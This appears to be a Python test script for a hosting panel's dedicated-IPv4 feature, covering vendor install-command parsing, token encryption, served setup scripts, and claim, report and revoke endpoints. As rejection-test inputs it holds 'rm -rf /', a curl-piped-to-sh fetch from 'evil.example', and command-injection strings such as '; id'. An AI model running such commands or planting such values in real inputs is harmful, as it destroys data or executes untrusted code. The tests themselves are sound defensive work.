import os, sys, tempfile, json, subprocess
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import core, ops, apps_catalog as ac, ipv4_script
P = F = 0
def ck(n, c, x=""):
    global P, F
    if c: P += 1
    else: F += 1; print("FAIL", n, x)
d = tempfile.mkdtemp(); cfg = core.load_config(os.path.join(d, "n.json")); cfg.update(db_path=os.path.join(d, "p.db"), backend="docker", base_url="https://panel.example.io")
import app as appmod; app = appmod.create_app(cfg, None); db = app.db; c = app.test_client()
uid = db.execute("INSERT INTO users(email,username,pw_hash,created_at) VALUES('a@b.c','a','x',1)").lastrowid
nid = db.execute("SELECT id FROM nodes LIMIT 1").fetchone()["id"]
cols = {r[1] for r in db.execute("PRAGMA table_info(servers)")}
base = dict(user_id=uid, node_id=nid, name="v1", container="v1", status="running", type="container", plan_key="x", plan_name="x", image_key="x", lxc_image="x", cpu=1, ram=1, disk=5, price=0, created_at=1, expires_at=9999999999)
base = {k: v for k, v in base.items() if k in cols}
sid = db.execute("INSERT INTO servers(%s) VALUES(%s)" % (",".join(base), ",".join("?" * len(base))), list(base.values())).lastrowid
AT = "curl -fsSL http://203.0.113.5:8443/api/v1/deployments/f926935c-8c5d-47c6-b3ac-0d93ad05fff2/install.sh | sudo bash -s -- --controller http://203.0.113.5:8443 --token atyro_enr_SECRETTOKEN0123456789abcdef --adapter vps_linux"
SV = "curl -fsSL https://labs.srvx.dev/install.sh | sh -s -- --token svtok_SECRETTOKEN0123456789abcdefgh"
ck("parse atyro", ac.parse_vendor(AT)["vendor"] == "atyro"); ck("parse sv", ac.parse_vendor(SV)["vendor"] == "sv")
for bad in ("rm -rf /", "curl https://evil.example/install.sh | sh -s -- --token aaaaaaaaaaaaaaaaaaaaaaaaaaaa"):
    try: ac.parse_vendor(bad); ck("bad rejected", False)
    except ValueError: ck("bad rejected", True)
r = ops.ipv4_create(db, uid, cfg["secret_key"], sid, AT, "https://panel.example.io")
code = r["command"].split("/ipv4/")[1].split(" ")[0]
ck("command is ours, no vendor info", r["command"].startswith("curl -fsSL https://panel.example.io/ipv4/") and "atyro" not in r["command"].lower() and "SECRET" not in r["command"])
row = db.execute("SELECT * FROM ip_codes WHERE id=?", (r["id"],)).fetchone(); ck("token encrypted at rest", "SECRET" not in json.dumps(dict(row)) and code not in json.dumps(dict(row)))
sc = c.get("/ipv4/" + code); t = sc.get_data(as_text=True); ck("script served", sc.status_code == 200 and "dedicated IPv4" in t and code in t and "SECRET" not in t and "atyro" not in t.lower())
open(os.path.join(d, "s.sh"), "w").write(t); ck("served script is valid bash", subprocess.run(["bash", "-n", os.path.join(d, "s.sh")], capture_output=True).returncode == 0)
ck("junk code is harmless", "not valid" in c.get("/ipv4/x';id").get_data(as_text=True))
cl = c.post("/api/ipv4/claim", json={"code": code}); b = cl.get_data(as_text=True)
ck("claim gives job", cl.status_code == 200 and "vendor=a\n" in b and "token=atyro_enr_SECRET" in b and "controller=http://203.0.113.5:8443" in b, b)
ck("bad code claim", c.post("/api/ipv4/claim", json={"code": "nope"}).status_code == 404)
rp = c.post("/api/ipv4/report", json={"code": code, "step": "Preparing", "progress": 40}); ck("report progress", rp.status_code == 200 and ops.ipv4_list(db)[0]["progress"] == 40)
ck("bad ip report refused", c.post("/api/ipv4/report", json={"code": code, "ip": "1.2.3.4; id", "done": True}).status_code == 404)
rp = c.post("/api/ipv4/report", json={"code": code, "step": "Done", "progress": 100, "ip": "198.51.100.7", "done": True}); ck("done", rp.status_code == 200)
row = db.execute("SELECT * FROM ip_codes WHERE id=?", (r["id"],)).fetchone(); ck("done stores IP and drops secret", row["status"] == "done" and row["ip"] == "198.51.100.7" and row["payload_enc"] == "")
ck("no reuse after done", c.post("/api/ipv4/claim", json={"code": code}).status_code == 410)
ck("server shows ded ip", db.execute("SELECT ip FROM ip_codes WHERE server_id=? AND status='done'", (sid,)).fetchone()["ip"] == "198.51.100.7")
r2 = ops.ipv4_create(db, uid, cfg["secret_key"], None, SV, "https://panel.example.io"); code2 = r2["command"].split("/ipv4/")[1].split(" ")[0]
for _ in range(3): c.post("/api/ipv4/claim", json={"code": code2})
ck("claims capped at 3", c.post("/api/ipv4/claim", json={"code": code2}).status_code == 410)
ops.ipv4_revoke(db, uid, r2["id"]); ck("revoked", db.execute("SELECT status FROM ip_codes WHERE id=?", (r2["id"],)).fetchone()[0] == "revoked")
try: ops.ipv4_create(db, uid, cfg["secret_key"], 99999, AT, "https://panel.example.io"); ck("unknown vps refused", False)
except ops.OpError: ck("unknown vps refused", True)
ck("admin endpoints need login", c.post("/api/admin/ipv4", json={"cmd": AT}).status_code in (401, 403) and c.get("/api/admin/ipv4").status_code in (401, 403))
# ---- test mode (harmless)
rt = ops.ipv4_create(db, uid, cfg["secret_key"], sid, "test", "https://panel.example.io"); ct = rt["command"].split("/ipv4/")[1].split(" ")[0]
tt = c.get("/ipv4/" + ct).get_data(as_text=True); open(os.path.join(d, "t.sh"), "w").write(tt); ck("test script valid bash", subprocess.run(["bash", "-n", os.path.join(d, "t.sh")], capture_output=True).returncode == 0)
ck("test claim is vendor d", "vendor=d\n" in c.post("/api/ipv4/claim", json={"code": ct}).get_data(as_text=True))
c.post("/api/ipv4/report", json={"code": ct, "step": "Test finished", "progress": 100, "done": True})
_r = db.execute("SELECT status,ip FROM ip_codes WHERE id=?", (rt["id"],)).fetchone(); ck("test run ends done with no IP", _r["status"] == "done" and not _r["ip"])
print("ipv4 tests: %d passed, %d failed" % (P, F)); sys.exit(1 if F else 0)
